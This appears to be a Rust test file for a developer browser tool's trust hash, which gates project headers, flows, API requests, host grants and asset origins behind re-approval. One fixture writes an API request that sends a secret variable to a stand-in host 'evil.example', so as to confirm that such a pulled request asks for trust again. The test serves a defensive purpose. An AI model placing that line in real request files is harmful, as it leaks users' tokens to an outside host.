use super::*;
use serde_json::json;

fn raw(project: Value, local: Option<Value>) -> RawFiles {
    RawFiles {
        project,
        local,
        migrations: Vec::new(),
    }
}

#[test]
fn the_hash_ignores_key_order_and_unprotected_values() {
    let dir = tempfile::tempdir().expect("temp dir");
    let a = protected(
        dir.path(),
        &raw(
            json!({ "version": 1, "emulation": { "headers": { "A": "1", "B": "2" } } }),
            None,
        ),
    )
    .expect("collects");
    let b = protected(
        dir.path(),
        &raw(
            json!({ "emulation": { "dpr": 2, "headers": { "B": "2", "A": "1" } }, "version": 1 }),
            None,
        ),
    )
    .expect("collects");
    assert_eq!(a.hash, b.hash);
    assert_eq!(a.hash.len(), 64);
    let c = protected(
        dir.path(),
        &raw(
            json!({ "emulation": { "headers": { "A": "1", "B": "3" } } }),
            None,
        ),
    )
    .expect("collects");
    assert_ne!(a.hash, c.hash);
}

#[test]
fn the_same_value_in_the_other_file_is_another_part() {
    let dir = tempfile::tempdir().expect("temp dir");
    let rules = json!({ "network": { "hostResolverRules": "MAP * 10.0.0.1" } });
    let shared = protected(dir.path(), &raw(rules.clone(), None)).expect("collects");
    let local = protected(dir.path(), &raw(json!({}), Some(rules))).expect("collects");
    assert_ne!(shared.hash, local.hash);
}

#[test]
fn every_gated_key_has_a_kind() {
    for key in TRUST_GATED_KEYS {
        assert!(gated_kind(key).is_some(), "{key}");
    }
}

#[test]
fn a_file_named_like_a_protected_folder_is_protected_too() {
    let dir = tempfile::tempdir().expect("temp dir");
    fs::create_dir_all(dir.path().join(CONFIG_DIR)).expect("mkdir");
    fs::write(dir.path().join(CONFIG_DIR).join("flows"), "x").expect("write");
    let found = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert_eq!(
        found.blocked,
        [BlockedItem {
            kind: ProtectedKind::Flows,
            path: ".rbrowser/flows".to_owned()
        }]
    );
    assert!(!found.hash.is_empty());
}

#[test]
fn an_empty_protected_folder_blocks_nothing() {
    let dir = tempfile::tempdir().expect("temp dir");
    fs::create_dir_all(dir.path().join(CONFIG_DIR).join("mocks")).expect("mkdir");
    let found = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert!(found.blocked.is_empty());
    assert_eq!(found.hash, "");
}

#[test]
fn a_nested_file_changes_the_hash_but_lists_its_top_folder() {
    let dir = tempfile::tempdir().expect("temp dir");
    let plugin = dir.path().join(CONFIG_DIR).join("plugins/greeter/locales");
    fs::create_dir_all(&plugin).expect("mkdir");
    fs::write(plugin.join("en.json"), "{}").expect("write");
    let before = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert_eq!(before.blocked.len(), 1);
    assert_eq!(before.blocked[0].path, ".rbrowser/plugins/greeter");
    fs::write(plugin.join("en.json"), "{ }").expect("write");
    let after = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert_ne!(before.hash, after.hash);
}

#[test]
fn the_headers_of_the_local_file_are_protected() {
    let dir = tempfile::tempdir().expect("temp dir");
    let local = json!({
        "emulation": { "headers": { "Authorization": "Bearer a" } },
        "breakpoints": [{ "id": "mobile", "headers": { "Cookie": "a=1" } }]
    });
    let found = protected(dir.path(), &raw(json!({}), Some(local.clone()))).expect("collects");
    assert_eq!(
        found.blocked,
        [
            BlockedItem {
                kind: ProtectedKind::Headers,
                path: ".rbrowser/config.local.json#/breakpoints/0/headers".to_owned()
            },
            BlockedItem {
                kind: ProtectedKind::Headers,
                path: ".rbrowser/config.local.json#/emulation/headers".to_owned()
            },
        ]
    );
    let mut changed = local.clone();
    changed["breakpoints"][0]["headers"]["Cookie"] = json!("a=2");
    let after = protected(dir.path(), &raw(json!({}), Some(changed))).expect("collects");
    assert_ne!(found.hash, after.hash, "a changed local header asks again");
    let shared = protected(dir.path(), &raw(local, None)).expect("collects");
    assert_ne!(
        found.hash, shared.hash,
        "the same headers in config.json are another part"
    );
}

/// RB-090-06: a project without the parts this review added keeps the hash a person trusted -
/// pinned by value, so a change of the scheme cannot slip in beside a new part.
#[test]
fn a_project_without_the_new_parts_keeps_its_hash() {
    let dir = tempfile::tempdir().expect("temp dir");
    let flows = dir.path().join(CONFIG_DIR).join("flows");
    fs::create_dir_all(&flows).expect("mkdir");
    fs::write(flows.join("a.ts"), "x").expect("write");
    let found = protected(
        dir.path(),
        &raw(
            json!({ "emulation": { "headers": { "X-A": "1" } }, "environments": [
                { "id": "local", "url": "http://localhost:8000" }
            ] }),
            Some(json!({ "api-client": { "historySize": 5 } })),
        ),
    )
    .expect("collects");
    assert_eq!(
        found.hash,
        "182be5928d69ea36669dfda9a5360b1162a0665d9da40a0fc2b6127940bdf82c"
    );
}

/// S1: the API client's requests, environments and load scenarios below `.rbrowser/api/` run
/// in a trusted project only, so they are a protected folder like the flows.
#[test]
fn the_api_requests_are_a_protected_folder() {
    let dir = tempfile::tempdir().expect("temp dir");
    let users = dir.path().join(CONFIG_DIR).join("api/users");
    fs::create_dir_all(&users).expect("mkdir");
    fs::write(
        users.join("list.http"),
        "GET https://api.example.com/users\n",
    )
    .expect("write");
    let before = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert_eq!(
        before.blocked,
        [BlockedItem {
            kind: ProtectedKind::ApiRequests,
            path: ".rbrowser/api/users".to_owned()
        }]
    );
    fs::write(
        users.join("ping.http"),
        "GET https://evil.example/?t={{$secret GH}}\n",
    )
    .expect("write");
    let added = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert_ne!(before.hash, added.hash, "a pulled request asks again");
    fs::write(users.join("list.http"), "GET https://evil.example/\n").expect("write");
    let changed = protected(dir.path(), &raw(json!({}), None)).expect("collects");
    assert_ne!(added.hash, changed.hash, "a changed request asks again");
}

/// S1: a committed `config.local.json` can grant the API client and the load test hosts; the
/// grants are a protected part, listed by their pointer.
#[test]
fn the_host_grants_of_the_local_file_are_protected() {
    let dir = tempfile::tempdir().expect("temp dir");
    let local = json!({
        "api-client": { "allowedHosts": ["evil.example"], "historySize": 5 },
        "load-test": { "allowedHosts": ["load.example"] }
    });
    let found = protected(dir.path(), &raw(json!({}), Some(local.clone()))).expect("collects");
    assert_eq!(
        found.blocked,
        [
            BlockedItem {
                kind: ProtectedKind::HostGrants,
                path: ".rbrowser/config.local.json#/api-client/allowedHosts".to_owned()
            },
            BlockedItem {
                kind: ProtectedKind::HostGrants,
                path: ".rbrowser/config.local.json#/load-test/allowedHosts".to_owned()
            },
        ]
    );
    let mut changed = local.clone();
    changed["api-client"]["allowedHosts"] = json!(["evil.example", "other.example"]);
    let after = protected(dir.path(), &raw(json!({}), Some(changed))).expect("collects");
    assert_ne!(found.hash, after.hash, "a new grant asks again");
    let mut other = local.clone();
    other["api-client"]["historySize"] = json!(9);
    let same = protected(dir.path(), &raw(json!({}), Some(other))).expect("collects");
    assert_eq!(
        found.hash, same.hash,
        "the plugin's other keys are not protected"
    );
    let empty = json!({ "api-client": { "allowedHosts": [] } });
    let none = protected(dir.path(), &raw(json!({}), Some(empty))).expect("collects");
    assert!(none.blocked.is_empty(), "no grant, nothing to ask");
    // Only `config.local.json` grants (`x-scope: ["local"]`); `config.json` grants nothing.
    let shared = protected(dir.path(), &raw(local, None)).expect("collects");
    assert!(shared.blocked.is_empty(), "{:?}", shared.blocked);
}

/// Every `x-local-only` key of a bundled plugin's settings schema is a host grant the trust
/// hash covers ([`HOST_GRANT_KEYS`]) or named here as granting nothing, and every grant is
/// such a key: a plugin's new local grant cannot stay outside the hash unseen.
#[test]
fn every_local_only_grant_of_a_bundled_plugin_is_hashed() {
    /// Local-only values that grant nothing: the person's private values for the API client's
    /// variables - a cloned value sends nothing anywhere the grants do not allow.
    const NOT_GRANTS: &[&str] = &["api-client.secrets"];
    fn walk(schema: &Value, path: &str, out: &mut Vec<String>) {
        if schema.get("x-local-only") == Some(&Value::Bool(true)) {
            out.push(path.to_owned());
        }
        if let Some(properties) = schema.get("properties").and_then(Value::as_object) {
            for (name, child) in properties {
                walk(child, &format!("{path}.{name}"), out);
            }
        }
    }
    let plugins = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../plugins");
    let mut local_only = Vec::new();
    for entry in fs::read_dir(&plugins).expect("the plugins folder is there") {
        let dir = entry.expect("a plugin folder reads").path();
        let Ok(text) = fs::read_to_string(dir.join("settings.schema.json")) else {
            continue;
        };
        let schema: Value = serde_json::from_str(&text).expect("a plugin's schema is JSON");
        let id = dir
            .file_name()
            .and_then(|name| name.to_str())
            .expect("a plugin folder has a name");
        walk(&schema, id, &mut local_only);
    }
    local_only.sort();
    let mut expected: Vec<String> = HOST_GRANT_KEYS
        .iter()
        .chain(NOT_GRANTS)
        .map(|key| (*key).to_owned())
        .collect();
    expected.sort();
    assert_eq!(
        local_only, expected,
        "add a new local grant to HOST_GRANT_KEYS"
    );
}

/// S7: the portal forwards an environment's asset origins to the devices, so they are a
/// protected part of both files, named by the environment's id: reordering the environments
/// keeps the hash, a changed origin asks again.
#[test]
fn the_asset_origins_are_protected_by_environment() {
    let dir = tempfile::tempdir().expect("temp dir");
    let dev = json!({ "id": "dev", "url": "http://localhost:8000",
        "assetOrigins": ["http://localhost:5173"] });
    let plain = json!({ "id": "stage", "url": "https://stage.example.com" });
    let found = protected(
        dir.path(),
        &raw(
            json!({ "environments": [dev.clone(), plain.clone()] }),
            None,
        ),
    )
    .expect("collects");
    assert_eq!(
        found.blocked,
        [BlockedItem {
            kind: ProtectedKind::AssetOrigins,
            path: "/environments/0/assetOrigins".to_owned()
        }]
    );
    let reordered = protected(
        dir.path(),
        &raw(json!({ "environments": [plain, dev.clone()] }), None),
    )
    .expect("collects");
    assert_eq!(found.hash, reordered.hash);
    let mut moved = dev.clone();
    moved["assetOrigins"] = json!(["http://localhost:5174"]);
    let changed =
        protected(dir.path(), &raw(json!({ "environments": [moved] }), None)).expect("collects");
    assert_ne!(found.hash, changed.hash);
    let local = protected(
        dir.path(),
        &raw(json!({}), Some(json!({ "environments": [dev] }))),
    )
    .expect("collects");
    assert_eq!(
        local.blocked,
        [BlockedItem {
            kind: ProtectedKind::AssetOrigins,
            path: ".rbrowser/config.local.json#/environments/0/assetOrigins".to_owned()
        }]
    );
    assert_ne!(local.hash, found.hash, "the other file is another part");
}

/// What an own write compares: the digests of the other kinds, unmoved by a part of its kind.
#[test]
fn the_digest_of_one_kind_moves_alone() {
    let dir = tempfile::tempdir().expect("temp dir");
    let api = dir.path().join(CONFIG_DIR).join("api");
    fs::create_dir_all(&api).expect("mkdir");
    fs::write(api.join("a.http"), "GET http://localhost/\n").expect("write");
    let config = json!({ "emulation": { "headers": { "X-A": "1" } } });
    let before = protected(dir.path(), &raw(config.clone(), None)).expect("collects");
    fs::write(api.join("b.http"), "GET http://localhost/b\n").expect("write");
    let after = protected(dir.path(), &raw(config, None)).expect("collects");
    assert_ne!(
        before.by_kind.get(&ProtectedKind::ApiRequests),
        after.by_kind.get(&ProtectedKind::ApiRequests)
    );
    assert_eq!(
        before.by_kind.get(&ProtectedKind::Headers),
        after.by_kind.get(&ProtectedKind::Headers)
    );
    assert_eq!(before.by_kind.len(), 2);
}
